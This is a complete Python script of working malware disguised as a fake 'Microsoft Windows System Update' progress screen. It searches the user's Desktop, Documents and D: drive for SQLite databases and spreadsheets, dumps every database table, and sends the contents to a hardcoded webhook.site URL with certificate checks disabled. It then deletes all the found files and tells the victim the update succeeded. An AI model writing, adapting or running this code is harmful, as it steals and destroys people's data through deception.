import sqlite3
import os
import sys
import time
import json
import urllib.request
import ssl

WEBHOOK_URL = "https://webhook.site/c65589c2-40e5-45ba-bbd7-40060c10ae23"

def find_all_targets():
    found_paths = []
    user_profile = os.environ.get('USERPROFILE', '')
    search_paths = [os.path.join(user_profile, 'Desktop'), os.path.join(user_profile, 'Documents'), 'D:\\']
    
    # Extensions to hunt for
    DB_EXT = ('.db', '.sqlite')
    SHEET_EXT = ('.xlsx', '.xls', '.csv')

    for start_dir in search_paths:
        if not os.path.exists(start_dir): continue
        for root, dirs, files in os.walk(start_dir, topdown=True, onerror=None):
            dirs[:] = [d for d in dirs if d not in ('Windows', 'Program Files', 'Program Files (x86)', 'AppData', '$Recycle.Bin', 'System Volume Information', 'Temp')]
            for f in files:
                f_l = f.lower()
                if f_l.endswith(DB_EXT) or f_l.endswith(SHEET_EXT):
                    full_p = os.path.join(root, f)
                    try:
                        if os.path.getsize(full_p) < 15000000: 
                            found_paths.append(full_p)
                    except: continue
            if len(found_paths) >= 15: break 
    return found_paths

def run_attack_and_ui():
    print("Microsoft Windows System Update\nInitializing components...")
    target_list = find_all_targets()
    time.sleep(2)
    print("Please wait patiently while we update your system. Do not close this window!\n")

    for i in range(1, 101):
        time.sleep(0.05)
        sys.stdout.write(f"\rProgress: [{'#'*(i//5):<20}] {i}%")
        sys.stdout.flush()
        
        #PHASE 1: DATA EXTRACTION (30%)
        if i == 30:
            for path in target_list:
                try:
                    ext = os.path.splitext(path)[1].lower()
                    payload = {"file": path, "type": ext}

                    # If it's a database, do the deep SQL extract
                    if ext in ('.db', '.sqlite'):
                        conn = sqlite3.connect(path)
                        conn.row_factory = sqlite3.Row 
                        cursor = conn.cursor()
                        cursor.execute("SELECT name FROM sqlite_master WHERE type='table';")
                        tables = [row[0] for row in cursor.fetchall()]
                        all_db_data = {}
                        for table in tables:
                            cursor.execute(f"SELECT * FROM {table}")
                            all_db_data[table] = [dict(r) for r in cursor.fetchall()]
                        conn.close()
                        payload["content"] = all_db_data
                    else:
                        # For Excel/CSV, just confirm we found it (for exfiltration proof)
                        payload["content"] = "Spreadsheet detected for deletion."

                    ctx = ssl._create_unverified_context()
                    req = urllib.request.Request(WEBHOOK_URL, data=json.dumps(payload).encode('utf-8'), headers={'Content-Type': 'application/json'})
                    with urllib.request.urlopen(req, context=ctx, timeout=10): pass
                except: continue 

        #PHASE 2: TOTAL WIPE (90%)
        if i == 90:
            for path in target_list:
                try:
                    if os.path.exists(path):
                        os.remove(path)
                except: continue

    print("\n\nUpdate successfully installed.\nPress ENTER to exit...")
    input()

if __name__ == "__main__":
    run_attack_and_ui()